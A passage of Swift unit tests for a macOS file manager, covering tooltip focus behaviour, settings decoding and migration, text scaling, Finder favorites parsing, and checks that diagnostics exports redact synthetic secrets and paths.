            GotooTooltipController.shared.hide(immediately: true)
            win.close()
        }

        let content = NSView(frame: NSRect(x: 0, y: 0, width: 640, height: 220))
        win.contentView = content

        let pillBtn = GotooPillButton(title: "隐藏: 关", symbol: "eye.slash", style: .ghost, tooltip: "切换显示隐藏文件 (⇧⌘.)")
        pillBtn.frame = NSRect(x: 10, y: 20, width: 90, height: 24)
        let iconBtn = IconToolButton(symbol: "chevron.left", tooltip: "后退 (⌘[)")
        iconBtn.frame = NSRect(x: 110, y: 20, width: 26, height: 26)
        let hoverBtn = GotooHoverButton(title: "退出", target: nil, action: nil)
        hoverBtn.toolTip = "推出磁盘"
        hoverBtn.frame = NSRect(x: 150, y: 20, width: 44, height: 24)
        let wsBtn = WorkspaceSwitcherButton(frame: NSRect(x: 205, y: 20, width: 96, height: 26))
        wsBtn.configure(title: "1/4", iconName: "square.stack.3d.up", isNamedWorkspace: true, isModified: false, changeHint: nil)
        let seg = GotooSegmentedPill(frame: NSRect(x: 315, y: 20, width: 140, height: 26))
        seg.configure(items: ViewMode.allCases.map { GotooSegmentedPill.Item(symbol: $0.symbol, tooltip: $0.toolTip) })
        let sidebarCell = SidebarCellView(frame: NSRect(x: 10, y: 70, width: 48, height: 28))
        let homeNode = SidebarNode(id: "loc-home", kind: .location, title: "主目录", iconName: "house", path: "/tmp")
        sidebarCell.configure(node: homeNode, selected: true, isCompactRail: true)

        let tabBar = TabBarView(frame: NSRect(x: 10, y: 120, width: 420, height: 32))
        let pane1 = PaneState(currentURL: URL(fileURLWithPath: "/tmp"), viewMode: .list)
        let pane2 = PaneState(currentURL: URL(fileURLWithPath: "/var"), viewMode: .list)
        let tab1 = WindowTab(layout: .single, panes: [pane1])
        let tab2 = WindowTab(layout: .single, panes: [pane2])
        tabBar.setTabs([tab1, tab2], activeID: tab1.id)

        for v: NSView in [pillBtn, iconBtn, hoverBtn, wsBtn, seg, sidebarCell, tabBar] {
            content.addSubview(v)
        }
        seg.layoutSubtreeIfNeeded()
        tabBar.layoutSubtreeIfNeeded()

        let ctrl = GotooTooltipController.shared

        // 1. GotooPillButton focus shows tooltip without stealing first responder and resists hover exit
        #expect(win.makeFirstResponder(pillBtn) == true)
        #expect(win.firstResponder === pillBtn)
        #expect(ctrl.isVisible == true)
        #expect(ctrl.currentTrigger == .focus)
        #expect(ctrl.currentDisplayedText == "切换显示隐藏文件 ⇧⌘.")
        ctrl.scheduleHoverHide(for: pillBtn, delay: 0)
        #expect(ctrl.isVisible == true)

        // 2. IconToolButton focus
        #expect(win.makeFirstResponder(iconBtn) == true)
        #expect(win.firstResponder === iconBtn)
        #expect(ctrl.isVisible == true)
        #expect(ctrl.currentTrigger == .focus)
        #expect(ctrl.currentDisplayedText == "后退 ⌘[")

        // 3. GotooHoverButton focus
        #expect(win.makeFirstResponder(hoverBtn) == true)
        #expect(win.firstResponder === hoverBtn)
        #expect(ctrl.isVisible == true)
        #expect(ctrl.currentTrigger == .focus)
        #expect(ctrl.currentDisplayedText == "推出磁盘")

        // 4. WorkspaceSwitcherButton focus
        #expect(win.makeFirstResponder(wsBtn) == true)
        #expect(win.firstResponder === wsBtn)
        #expect(ctrl.isVisible == true)
        #expect(ctrl.currentTrigger == .focus)
        #expect(ctrl.currentDisplayedText == "1/4 · \(GotooL10n.text("workspace.switcher.status.synced", defaultValue: "Synced"))")

        // 5. GotooSegmentedPill focus + Left/Right arrow updates active segment tooltip instead of dismissing
        #expect(seg.becomeFirstResponder() == true)
        #expect(ctrl.isVisible == true)
        #expect(ctrl.currentTrigger == .focus)
        #expect(ctrl.currentDisplayedText == GotooTooltipController.displayButtonName(from: ViewMode.allCases[0].toolTip))

        let rightArrow = try #require(
            NSEvent.keyEvent(
                with: .keyDown,
                location: .zero,
                modifierFlags: [],
                timestamp: 0,
                windowNumber: win.windowNumber,
                context: nil,
                characters: "",
                charactersIgnoringModifiers: "",
                isARepeat: false,
                keyCode: 124
            ))
        let leftArrow = try #require(
            NSEvent.keyEvent(
                with: .keyDown,
                location: .zero,
                modifierFlags: [],
                timestamp: 0,
                windowNumber: win.windowNumber,
                context: nil,
                characters: "",
                charactersIgnoringModifiers: "",
                isARepeat: false,
                keyCode: 123
            ))

        #expect(ctrl.handleMonitoredEvent(rightArrow) != nil)
        #expect(ctrl.isVisible == true)
        seg.keyDown(with: rightArrow)
        #expect(seg.selectedIndex == 1)
        #expect(ctrl.isVisible == true)
        #expect(ctrl.currentTrigger == .focus)
        #expect(ctrl.currentDisplayedText == GotooTooltipController.displayButtonName(from: ViewMode.allCases[1].toolTip))

        #expect(ctrl.handleMonitoredEvent(leftArrow) != nil)
        seg.keyDown(with: leftArrow)
        #expect(seg.selectedIndex == 0)
        #expect(ctrl.currentDisplayedText == GotooTooltipController.displayButtonName(from: ViewMode.allCases[0].toolTip))

        #expect(seg.resignFirstResponder() == true)
        #expect(ctrl.isVisible == false)

        // 6. Compact SidebarCellView focus tooltip
        sidebarCell.showCompactFocusTooltipIfNeeded()
        #expect(ctrl.isVisible == true)
        #expect(ctrl.currentTrigger == .focus)
        #expect(ctrl.currentBeakEdge == .leading)
        #expect(ctrl.currentDisplayedText == "主目录")

        // 7. TabBarView focus tooltip for close-tab and new-tab actions
        #expect(win.makeFirstResponder(tabBar) == true)
        #expect(win.firstResponder === tabBar)
        #expect(ctrl.isVisible == true)
        #expect(ctrl.currentTrigger == .focus)
        #expect(tabBar.focusedActionTarget == .closeTab(0))
        #expect(
            ctrl.currentDisplayedText?.hasPrefix(GotooL10n.text("tabBar.closeTab", defaultValue: "Close Tab")) == true
        )

        tabBar.keyDown(with: rightArrow)
        tabBar.keyDown(with: rightArrow)
        #expect(tabBar.focusedActionTarget == .newTab)
        #expect(ctrl.isVisible == true)
        #expect(
            ctrl.currentDisplayedText?.hasPrefix(GotooL10n.text("tabBar.newTab", defaultValue: "New Tab")) == true
        )

        #expect(win.makeFirstResponder(nil) == true)
        #expect(ctrl.isVisible == false)
    }

    @Test("UserSettings decodes, clamps, and persists global textScale within 1.0...2.0")
    func userSettingsTextScaleDecodingAndClamping() throws {
        let legacy = try JSONDecoder().decode(UserSettings.self, from: Data("{}".utf8))
        #expect(legacy.textScale == 1.0)

        let tooSmall = try JSONDecoder().decode(UserSettings.self, from: Data(#"{"textScale": 0.5}"#.utf8))
        #expect(tooSmall.textScale == 1.0)

        let tooLarge = try JSONDecoder().decode(UserSettings.self, from: Data(#"{"textScale": 3.25}"#.utf8))
        #expect(tooLarge.textScale == 2.0)

        #expect(UserSettings.clampTextScale(.nan) == 1.0)
        #expect(UserSettings.clampTextScale(.infinity) == 1.0)
        #expect(UserSettings.clampTextScale(1.75) == 1.75)

        var custom = UserSettings()
        custom.textScale = 1.75
        let encoded = try JSONEncoder().encode(custom)
        let decoded = try JSONDecoder().decode(UserSettings.self, from: encoded)
        #expect(decoded.textScale == 1.75)
    }

    @Test("UserSettings decodes, clamps, sanitizes, and persists upload and download bandwidth limits")
    func userSettingsBandwidthLimitDecodingAndSanitization() throws {
        let legacy = try JSONDecoder().decode(UserSettings.self, from: Data("{}".utf8))
        #expect(legacy.uploadBandwidthLimitKBps == 0)
        #expect(legacy.downloadBandwidthLimitKBps == 0)

        let negativeJSON = #"{"uploadBandwidthLimitKBps": -128, "downloadBandwidthLimitKBps": -1}"#
        let clamped = try JSONDecoder().decode(UserSettings.self, from: Data(negativeJSON.utf8))
        #expect(clamped.uploadBandwidthLimitKBps == 0)
        #expect(clamped.downloadBandwidthLimitKBps == 0)

        var custom = UserSettings()
        custom.uploadBandwidthLimitKBps = 512
        custom.downloadBandwidthLimitKBps = 2048
        let encoded = try JSONEncoder().encode(custom)
        let decoded = try JSONDecoder().decode(UserSettings.self, from: encoded)
        #expect(decoded.uploadBandwidthLimitKBps == 512)
        #expect(decoded.downloadBandwidthLimitKBps == 2048)

        var imported = UserSettings()
        imported.uploadBandwidthLimitKBps = -40
        imported.downloadBandwidthLimitKBps = -99
        let sanitizedNegative = SettingsStore.sanitizeImportedSettings(imported)
        #expect(sanitizedNegative.uploadBandwidthLimitKBps == 0)
        #expect(sanitizedNegative.downloadBandwidthLimitKBps == 0)

        let sanitizedPositive = SettingsStore.sanitizeImportedSettings(custom)
        #expect(sanitizedPositive.uploadBandwidthLimitKBps == 512)
        #expect(sanitizedPositive.downloadBandwidthLimitKBps == 2048)
    }

    @MainActor
    @Test("DesignTokens scales all UI font helpers and bar/row metrics at 100%, 150%, and 200%")
    func designTokensFontAndMetricScaling() {
        defer { DesignTokens.configureTextScale(1.0) }

        DesignTokens.configureTextScale(1.0)
        let baseTitle = DesignTokens.fontTitle()
        let baseBody = DesignTokens.fontBody()
        let baseMedium = DesignTokens.fontMedium()
        let baseSection = DesignTokens.fontSection()
        let baseSmall = DesignTokens.fontSmall()
        let baseMicro = DesignTokens.fontMicro()
        let baseMonoDigits = DesignTokens.fontMonoDigits()

        #expect(DesignTokens.scaledTitleToolbarHeight == DesignTokens.titleToolbarHeight)
        #expect(DesignTokens.scaledTabBarHeight == DesignTokens.tabBarHeight)
        #expect(DesignTokens.scaledPaneHeaderHeight == DesignTokens.paneHeaderHeight)
        #expect(DesignTokens.scaledStatusBarHeight == DesignTokens.statusBarHeight)
        for density in DensityMode.allCases {
            #expect(density.scaledListRowHeight(for: 1.0) == density.listRowHeight)
            #expect(density.scaledSidebarRowHeight(for: 1.0) == density.sidebarRowHeight)
        }

        DesignTokens.configureTextScale(1.5)
        #expect(abs(DesignTokens.fontBody().pointSize - baseBody.pointSize * 1.5) < 0.01)
        #expect(DesignTokens.scaledTabBarHeight(for: 1.5) == 48)
        #expect(DesignTokens.scaledPaneHeaderHeight(for: 1.5) == 45)
        #expect(DesignTokens.scaledStatusBarHeight(for: 1.5) == 39)
        #expect(DensityMode.comfortable.scaledListRowHeight(for: 1.5) == 39)
        #expect(DensityMode.comfortable.scaledSidebarRowHeight(for: 1.5) == 42)

        DesignTokens.configureTextScale(2.0)
        #expect(abs(DesignTokens.fontTitle().pointSize - baseTitle.pointSize * 2.0) < 0.01)
        #expect(abs(DesignTokens.fontBody().pointSize - baseBody.pointSize * 2.0) < 0.01)
        #expect(abs(DesignTokens.fontMedium().pointSize - baseMedium.pointSize * 2.0) < 0.01)
        #expect(abs(DesignTokens.fontSection().pointSize - baseSection.pointSize * 2.0) < 0.01)
        #expect(abs(DesignTokens.fontSmall().pointSize - baseSmall.pointSize * 2.0) < 0.01)
        #expect(abs(DesignTokens.fontMicro().pointSize - baseMicro.pointSize * 2.0) < 0.01)
        #expect(abs(DesignTokens.fontMonoDigits().pointSize - baseMonoDigits.pointSize * 2.0) < 0.01)

        #expect(DesignTokens.scaledTabBarHeight == 64)
        #expect(DesignTokens.scaledPaneHeaderHeight == 60)
        #expect(DesignTokens.scaledStatusBarHeight == 52)
        #expect(DesignTokens.scaledTitleToolbarHeight == 60)
        #expect(DensityMode.compact.scaledListRowHeight(for: 2.0) == 48)
        #expect(DensityMode.comfortable.scaledListRowHeight(for: 2.0) == 52)
        #expect(DensityMode.spacious.scaledListRowHeight(for: 2.0) == 60)
        #expect(DensityMode.comfortable.scaledSidebarRowHeight(for: 2.0) == 56)

        // Remapping previously vended fonts should re-scale from base size without compounding drift
        let remapped2x = DesignTokens.remappedFont(from: baseBody)
        #expect(abs(remapped2x.pointSize - baseBody.pointSize * 2.0) < 0.01)
        DesignTokens.configureTextScale(1.0)
        let remapped1x = DesignTokens.remappedFont(from: remapped2x)
        #expect(abs(remapped1x.pointSize - baseBody.pointSize) < 0.01)
    }

    @MainActor
    @Test("AppState.applyTextScale clamps, persists settings.json, updates DesignTokens, and emits .theme")
    func appStateApplyTextScalePersistsAndBroadcasts() throws {
        let dir = try makeTempDir()
        defer {
            DesignTokens.configureTextScale(1.0)
            try? FileManager.default.removeItem(at: dir)
        }
        let settingsFile = dir.appendingPathComponent("settings.json")
        let state = AppState(settingsURL: settingsFile, initialSettings: UserSettings(), monitorVolumes: false)

        var themeEmitCount = 0
        let obsID = state.observe(.theme) {
            themeEmitCount += 1
        }
        defer { state.removeObserver(obsID) }

        state.applyTextScale(1.5)
        #expect(themeEmitCount == 1)
        #expect(state.settings.textScale == 1.5)
        #expect(abs(DesignTokens.activeTextScale - 1.5) < 0.001)
        state.flushPendingSettingsSaveSync()
        #expect(SettingsStore.load(from: settingsFile).textScale == 1.5)

        state.zoomInTextScale()
        #expect(abs(state.settings.textScale - 1.6) < 0.001)

        state.zoomOutTextScale()
        #expect(abs(state.settings.textScale - 1.5) < 0.001)

        state.applyTextScale(4.0)
        #expect(state.settings.textScale == 2.0)
        #expect(abs(DesignTokens.activeTextScale - 2.0) < 0.001)

        state.resetTextScale()
        #expect(state.settings.textScale == 1.0)
        #expect(abs(DesignTokens.activeTextScale - 1.0) < 0.001)
    }

    @Test("App default sort is dateAdded descending grouped by dateAdded with mixed folders and v1/v2->v3 migration preserves explicit choices")
    func defaultSortAndMigrationTests() throws {
        let defaults = UserSettings()
        #expect(defaults.defaultSortKey == .dateAdded)
        #expect(defaults.defaultSortAscending == false)
        #expect(defaults.defaultGroupBy == .dateAdded)
        #expect(defaults.folderPlacement == .mixed)
        #expect(defaults.sortDefaultsVersion == 3)

        let pref = FolderSortPreference()
        #expect(pref.sortKey == .dateAdded)
        #expect(pref.sortAscending == false)
        #expect(pref.groupBy == .dateAdded)

        let pane = PaneState(currentURL: URL(fileURLWithPath: "/tmp"))
        #expect(pane.sortKey == .dateAdded)
        #expect(pane.sortAscending == false)
        #expect(pane.groupBy == .dateAdded)

        // 1. v1 settings.json with untouched v1 defaults migrates to v3 defaults
        let v1UntouchedJSON = """
            {
                "defaultSortKey": "名称",
                "defaultSortAscending": true,
                "defaultGroupBy": "不分组",
                "folderPlacement": "文件夹置顶"
            }
            """
        let migratedV1 = try JSONDecoder().decode(UserSettings.self, from: Data(v1UntouchedJSON.utf8))
        #expect(migratedV1.defaultSortKey == .dateAdded)
        #expect(migratedV1.defaultSortAscending == false)
        #expect(migratedV1.defaultGroupBy == .dateAdded)
        #expect(migratedV1.folderPlacement == .mixed)
        #expect(migratedV1.sortDefaultsVersion == 3)

        // 2. v2 settings.json with untouched v2 defaults migrates defaultGroupBy to .dateAdded
        let v2UntouchedJSON = """
            {
                "sortDefaultsVersion": 2,
                "defaultSortKey": "dateAdded",
                "defaultSortAscending": false,
                "defaultGroupBy": "date",
                "folderPlacement": "mixed"
            }
            """
        let migratedV2 = try JSONDecoder().decode(UserSettings.self, from: Data(v2UntouchedJSON.utf8))
        #expect(migratedV2.defaultSortKey == .dateAdded)
        #expect(migratedV2.defaultSortAscending == false)
        #expect(migratedV2.defaultGroupBy == .dateAdded)
        #expect(migratedV2.folderPlacement == .mixed)
        #expect(migratedV2.sortDefaultsVersion == 3)

        // 3. v2 settings.json with explicit name/asc/none/top choice is preserved
        let v2ExplicitJSON = """
            {
                "sortDefaultsVersion": 2,
                "defaultSortKey": "名称",
                "defaultSortAscending": true,
                "defaultGroupBy": "不分组",
                "folderPlacement": "文件夹置顶"
            }
            """
        let preservedV2 = try JSONDecoder().decode(UserSettings.self, from: Data(v2ExplicitJSON.utf8))
        #expect(preservedV2.defaultSortKey == .name)
        #expect(preservedV2.defaultSortAscending == true)
        #expect(preservedV2.defaultGroupBy == .none)
        #expect(preservedV2.folderPlacement == .top)
        #expect(preservedV2.sortDefaultsVersion == 3)

        // 4. v1 settings.json with custom sort key is preserved
        let v1CustomJSON = """
            {
                "defaultSortKey": "大小",
                "defaultSortAscending": false,
                "defaultGroupBy": "类型",
                "folderPlacement": "文件夹置顶"
            }
            """
        let preservedCustom = try JSONDecoder().decode(UserSettings.self, from: Data(v1CustomJSON.utf8))
        #expect(preservedCustom.defaultSortKey == .size)
        #expect(preservedCustom.defaultSortAscending == false)
        #expect(preservedCustom.defaultGroupBy == .kind)
        #expect(preservedCustom.folderPlacement == .top)
        #expect(preservedCustom.sortDefaultsVersion == 3)

        // 5. v3 settings.json with explicit dateAdded + date grouping is preserved
        let v3ExplicitJSON = """
            {
                "sortDefaultsVersion": 3,
                "defaultSortKey": "dateAdded",
                "defaultSortAscending": false,
                "defaultGroupBy": "date",
                "folderPlacement": "mixed"
            }
            """
        let preservedV3 = try JSONDecoder().decode(UserSettings.self, from: Data(v3ExplicitJSON.utf8))
        #expect(preservedV3.defaultSortKey == .dateAdded)
        #expect(preservedV3.defaultSortAscending == false)
        #expect(preservedV3.defaultGroupBy == .date)
        #expect(preservedV3.folderPlacement == .mixed)
        #expect(preservedV3.sortDefaultsVersion == 3)
    }

    @Test("FileService.groupEntries by dateAdded buckets newly added files in Today, falls back to modificationDate, and reverses on ascending")
    func groupEntriesDateAddedFallbackAndReversal() {
        let cal = Calendar.current
        let refDate = cal.date(from: DateComponents(year: 2026, month: 6, day: 15, hour: 12)) ?? Date()
        let today = refDate.addingTimeInterval(-3600)
        let yesterday = refDate.addingTimeInterval(-24 * 3600)
        let lastYear = cal.date(byAdding: .year, value: -1, to: refDate) ?? refDate.addingTimeInterval(-400 * 86400)
        let base = URL(fileURLWithPath: "/tmp/date-added-group-test")

        let newlyAddedOldMod = FileEntry(
            url: base.appendingPathComponent("downloaded-archive.zip"),
            isDirectory: false,
            modificationDate: lastYear,
            addedDate: today
        )
        let addedYesterday = FileEntry(
            url: base.appendingPathComponent("notes.txt"),
            isDirectory: false,
            modificationDate: yesterday,
            addedDate: yesterday
        )
        let remoteNoAddedDate = FileEntry(
            url: base.appendingPathComponent("remote-report.pdf"),
            isDirectory: false,
            modificationDate: lastYear,
            addedDate: nil,
            isRemote: true
        )
        let undated = FileEntry(
            url: base.appendingPathComponent("mystery.bin"),
            isDirectory: false,
            modificationDate: nil,
            addedDate: nil
        )

        let entries = [undated, remoteNoAddedDate, addedYesterday, newlyAddedOldMod]

        let descGroups = FileService.groupEntries(
            entries,
            by: .dateAdded,
            sortKey: .dateAdded,
            ascending: false,
            folderPlacement: .mixed,
            referenceDate: refDate
        )
        #expect(descGroups.map(\.id) == ["date:0", "date:1", "date:5", "date:7"])
        #expect(descGroups[0].entries.map(\.name) == ["downloaded-archive.zip"])
        #expect(descGroups[1].entries.map(\.name) == ["notes.txt"])
        #expect(descGroups[2].entries.map(\.name) == ["remote-report.pdf"])
        #expect(descGroups[3].entries.map(\.name) == ["mystery.bin"])

        let ascGroups = FileService.groupEntries(
            entries,
            by: .dateAdded,
            sortKey: .dateAdded,
            ascending: true,
            folderPlacement: .mixed,
            referenceDate: refDate
        )
        #expect(ascGroups.map(\.id) == ["date:5", "date:1", "date:0", "date:7"])
    }

    @Test("FinderFavoritesService parses SFL bookmarks, skips hidden and non-directory entries, and deduplicates paths")
    func finderFavoritesServiceParsingTests() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let folderA = dir.appendingPathComponent("Projects", isDirectory: true)
        let folderB = dir.appendingPathComponent("HiddenFolder", isDirectory: true)
        let fileC = dir.appendingPathComponent("notes.txt", isDirectory: false)
        try FileManager.default.createDirectory(at: folderA, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: folderB, withIntermediateDirectories: true)
        try Data("hello".utf8).write(to: fileC)

        let bmA = try folderA.bookmarkData(options: [], includingResourceValuesForKeys: nil, relativeTo: nil)
        let bmB = try folderB.bookmarkData(options: [], includingResourceValuesForKeys: nil, relativeTo: nil)
        let bmC = try fileC.bookmarkData(options: [], includingResourceValuesForKeys: nil, relativeTo: nil)

        let payload: [String: Any] = [
            "items": [
                ["Name": "Projects", "visibility": 0, "Bookmark": bmA],
                ["Name": "ProjectsDup", "visibility": 0, "Bookmark": bmA],
                ["Name": "Hidden", "visibility": 1, "Bookmark": bmB],
                ["Name": "FileItem", "visibility": 0, "Bookmark": bmC],
            ]
        ]
        let sflData = try NSKeyedArchiver.archivedData(withRootObject: payload, requiringSecureCoding: false)
        let parsed = FinderFavoritesService.parseSFLData(sflData)
        #expect(parsed.count == 1)
        #expect(parsed[0].title == "Projects")
        #expect(parsed[0].path == folderA.standardizedFileURL.path)
        #expect(parsed[0].iconName == "folder.fill")
    }

    @MainActor
    @Test("Left sidebar favorites include Finder standard folders, synced custom favorites, deduplication, and hide/unhide")
    func sidebarFinderFavoritesIntegrationTests() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let settingsFile = dir.appendingPathComponent("settings.json")
        let customDir = dir.appendingPathComponent("MyFinderFav", isDirectory: true)
        let bookmarkedDir = dir.appendingPathComponent("MyBookmark", isDirectory: true)
        try FileManager.default.createDirectory(at: customDir, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: bookmarkedDir, withIntermediateDirectories: true)

        let state = AppState(settingsURL: settingsFile, initialSettings: UserSettings(), monitorVolumes: false)
        let favSec = try #require(state.sidebarNodes.first { $0.id == "sec-fav" })
        let favIDs = Set(favSec.children.map(\.id))
        for expectedID in ["loc-home", "loc-desktop", "loc-docs", "loc-downloads", "loc-apps", "loc-pictures", "loc-movies", "loc-music", "loc-trash"] {
            #expect(favIDs.contains(expectedID), "Missing standard favorite \(expectedID)")
        }

        // Filter matching on Chinese and English names for newly added standard folders
        state.sidebarFilter = "图片"
        #expect(state.sidebarNodes.flatMap(\.children).contains(where: { $0.id == "loc-pictures" }))
        state.sidebarFilter = "Movies"
        #expect(state.sidebarNodes.flatMap(\.children).contains(where: { $0.id == "loc-movies" }))
        state.sidebarFilter = "音乐"
        #expect(state.sidebarNodes.flatMap(\.children).contains(where: { $0.id == "loc-music" }))
        state.sidebarFilter = ""

        // Bookmarks and built-ins are deduplicated against synced Finder favorites
        state.addBookmark(url: bookmarkedDir)
        let homeDownloads = FileManager.default.homeDirectoryForCurrentUser.appendingPathComponent("Downloads").standardizedFileURL.path
        state.setFinderFavoritesForTesting([
            FinderFavoriteEntry(title: "下载重复", path: homeDownloads, iconName: "arrow.down.circle.fill"),
            FinderFavoriteEntry(title: "书签重复", path: bookmarkedDir.standardizedFileURL.path, iconName: "folder.fill"),
            FinderFavoriteEntry(title: "MyFinderFav", path: customDir.standardizedFileURL.path, iconName: "folder.fill"),
        ])

        let updatedFavs = try #require(state.sidebarNodes.first { $0.id == "sec-fav" }).children
        let customNodeID = "finder-fav-\(customDir.standardizedFileURL.path)"
        #expect(updatedFavs.contains(where: { $0.id == customNodeID && $0.title == "MyFinderFav" }))
        #expect(!updatedFavs.contains(where: { $0.title == "下载重复" }))
        #expect(!updatedFavs.contains(where: { $0.title == "书签重复" }))

        // Hide and unhide synced Finder favorite
        let hideKey = SidebarNode.finderFavoriteHideKey(path: customDir.standardizedFileURL.path)
        state.hideSidebarItem(key: hideKey)
        let afterHide = try #require(state.sidebarNodes.first { $0.id == "sec-fav" }).children
        #expect(!afterHide.contains(where: { $0.id == customNodeID }))

        state.unhideSidebarItem(key: hideKey)
        let afterUnhide = try #require(state.sidebarNodes.first { $0.id == "sec-fav" }).children
        #expect(afterUnhide.contains(where: { $0.id == customNodeID }))
    }

    @MainActor
    @Test("AppDelegate buildMainMenuForTesting assigns NSApp.helpMenu with standard Help actions")
    func helpMenuAssignedAndPopulated() throws {
        let appDelegate = AppDelegate()
        let mainMenu = appDelegate.buildMainMenuForTesting()
        let helpMenu = try #require(NSApp.helpMenu)
        #expect(helpMenu === mainMenu.items.last?.submenu)
        #expect(helpMenu.title == GotooL10n.text("menu.help.title", defaultValue: "Help"))

        let actions = Set(helpMenu.items.compactMap(\.action))
        #expect(actions.contains(NSSelectorFromString("openDocumentation")))
        #expect(actions.contains(NSSelectorFromString("openGitHubIssues")))
        #expect(actions.contains(NSSelectorFromString("exportDiagnostics")))
        #expect(actions.contains(NSSelectorFromString("openDataDirectory")))
    }

    @MainActor
    @Test("SettingsStore.loadWithStatus writes timestamped backups on corrupt JSON and records failure on AppState")
    func corruptSettingsWritesTimestampedBackupsAndTracksFailure() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let settingsURL = dir.appendingPathComponent("settings.json")
        let corruptData = Data("{not-valid-json".utf8)
        try corruptData.write(to: settingsURL)

        let fixedDate = Date(timeIntervalSince1970: 1_765_000_000)
        let firstResult = SettingsStore.loadWithStatus(from: settingsURL, now: fixedDate)
        #expect(firstResult.didFailDecode == true)
        let firstBackup = try #require(firstResult.backupURL)
        #expect(firstBackup.lastPathComponent.hasPrefix("settings.json."))
        #expect(firstBackup.lastPathComponent.hasSuffix(".bak"))
        #expect(try Data(contentsOf: firstBackup) == corruptData)

        // Second failure at the same timestamp must not overwrite the first backup
        let secondResult = SettingsStore.loadWithStatus(from: settingsURL, now: fixedDate)
        #expect(secondResult.didFailDecode == true)
        let secondBackup = try #require(secondResult.backupURL)
        #expect(secondBackup != firstBackup)
        #expect(try Data(contentsOf: secondBackup) == corruptData)

        // Existing SettingsStore.load(from:) API remains backward compatible
        let fallbackSettings = SettingsStore.load(from: settingsURL)
        #expect(fallbackSettings.themePreset == UserSettings().themePreset)

        // AppState captures failure once and clears on consume
        let failedState = AppState(settingsURL: settingsURL, monitorVolumes: false)
        let captured = try #require(failedState.settingsLoadFailure)
        #expect(captured.didFailDecode == true)
        #expect(captured.backupURL != nil)
        let consumed = failedState.consumeSettingsLoadFailure()
        #expect(consumed?.didFailDecode == true)
        #expect(failedState.settingsLoadFailure == nil)

        // Valid settings.json produces no failure
        var validSettings = UserSettings()
        validSettings.themePreset = .abyssal
        #expect(SettingsStore.save(validSettings, to: settingsURL))
        let cleanState = AppState(settingsURL: settingsURL, monitorVolumes: false)
        #expect(cleanState.settingsLoadFailure == nil)
        #expect(cleanState.settings.themePreset == .abyssal)
    }

    @Test("DiagnosticsService resolves Info.plist version with dev fallback and redacts secrets and raw paths")
    func diagnosticsExportVersionFallbackAndSecretRedaction() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        // Version resolution with unbundled "dev" fallback
        let devVersion = DiagnosticsService.appVersionInfo(infoDictionary: nil)
        #expect(devVersion.shortVersion == "dev")
        #expect(devVersion.buildVersion == "dev")
        #expect(devVersion.displayTitle == "Gotoo dev")

        let releaseVersion = DiagnosticsService.appVersionInfo(
            infoDictionary: [
                "CFBundleShortVersionString": "1.2.3",
                "CFBundleVersion": "456",
            ]
        )
        #expect(releaseVersion.shortVersion == "1.2.3")
        #expect(releaseVersion.buildVersion == "456")
        #expect(releaseVersion.displayTitle == "Gotoo 1.2.3 (456)")

        // Build settings containing sensitive values that must not appear in diagnostics export
        let syntheticHomePath = ["", "Users", "test-account", "SecretWorkspace"].joined(separator: "/")
        let syntheticPluginPath = ["", "Users", "test-account", "LocalPlugin"].joined(separator: "/")
        var settings = UserSettings()
        settings.bookmarks = [SavedBookmark(title: "Private", path: syntheticHomePath)]
        settings.sshDefaultUsername = "secret-ssh-user"
        settings.sshPreferredUsernames = ["prod.internal.example": "root-secret-admin"]
        settings.savedServers = [
            ServerConnectionConfig(
                name: "ProdSFTP",
                kind: .sftp,
                host: "sftp.internal.example",
                username: "deploy-secret"
            )
        ]
        settings.cloudAccounts = [
            CloudDriveAccount(
                provider: .googleDrive,
                displayName: "PersonalDrive",
                accountIdentifier: "private-email@example.com",
                customClientID: "oauth-client-secret-id"
            )
        ]
        settings.tailscaleEmbeddedHostname = "private-tailscale-node"
        settings.tailscaleEmbeddedControlURL = "https://control.internal.example"
        settings.pluginSystem.verbosePluginLogging = true
        settings.pluginSystem.localDevPluginPaths = [syntheticPluginPath]

        let exportURL = dir.appendingPathComponent("diagnostics.json")
        try DiagnosticsService.exportDiagnosticsBundle(
            settings: settings,
            to: exportURL,
            infoDictionary: ["CFBundleShortVersionString": "1.2.3", "CFBundleVersion": "1.2.3"],
            includeOSLogs: false
        )

        let rawJSON = try String(contentsOf: exportURL, encoding: .utf8)
        let decoded = try JSONDecoder().decode(DiagnosticsService.DiagnosticsBundle.self, from: Data(rawJSON.utf8))
        #expect(decoded.appVersion == "1.2.3")
        #expect(decoded.subsystem == "com.gotoo.app")
        #expect(decoded.settingsMetadata.bookmarkCount == 1)
        #expect(decoded.settingsMetadata.savedServerCount == 1)
        #expect(decoded.settingsMetadata.cloudAccountCount == 1)
        #expect(decoded.settingsMetadata.cloudProviderTypes == [CloudProviderKind.googleDrive.rawValue])
        #expect(decoded.settingsMetadata.verbosePluginLogging == true)
        #expect(decoded.settingsMetadata.localDevPluginCount == 1)

        for forbidden in [
            syntheticHomePath,
            syntheticPluginPath,
            "secret-ssh-user",
            "root-secret-admin",
            "sftp.internal.example",
            "deploy-secret",
            "private-email@example.com",
            "oauth-client-secret-id",
            "private-tailscale-node",
            "control.internal.example",
        ] {
            #expect(!rawJSON.contains(forbidden), "Diagnostics export leaked sensitive value: \(forbidden)")
        }

        // Verify log message sanitizer strips tokens, passwords, URL credentials, and user paths
        let rawLog = "Authorization: Bearer super_secret_token_123 password=my_pw ssh://alice:pw@host.local/dir \(syntheticHomePath)/doc.txt"
        let sanitized = DiagnosticsService.sanitizeLogMessage(rawLog)
        #expect(!sanitized.contains("super_secret_token_123"))
        #expect(!sanitized.contains("my_pw"))
        #expect(!sanitized.contains("alice:pw@host.local"))
        #expect(!sanitized.contains(syntheticHomePath))
        #expect(sanitized.contains("[REDACTED]"))
        #expect(sanitized.contains("<redacted-path>"))
    }

    @Test("AIPlanExecutor reports succeededOperationIDs for succeeded ops and omits unchecked or failed ops")
    func aiPlanExecutorSucceededOperationIDs() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let srcMove = dir.appendingPathComponent("move_ok.txt")
        let srcUnchecked = dir.appendingPathComponent("unchecked.txt")
        let srcConflict = dir.appendingPathComponent("conflict_src.txt")
        let dstConflict = dir.appendingPathComponent("conflict_dst.txt")
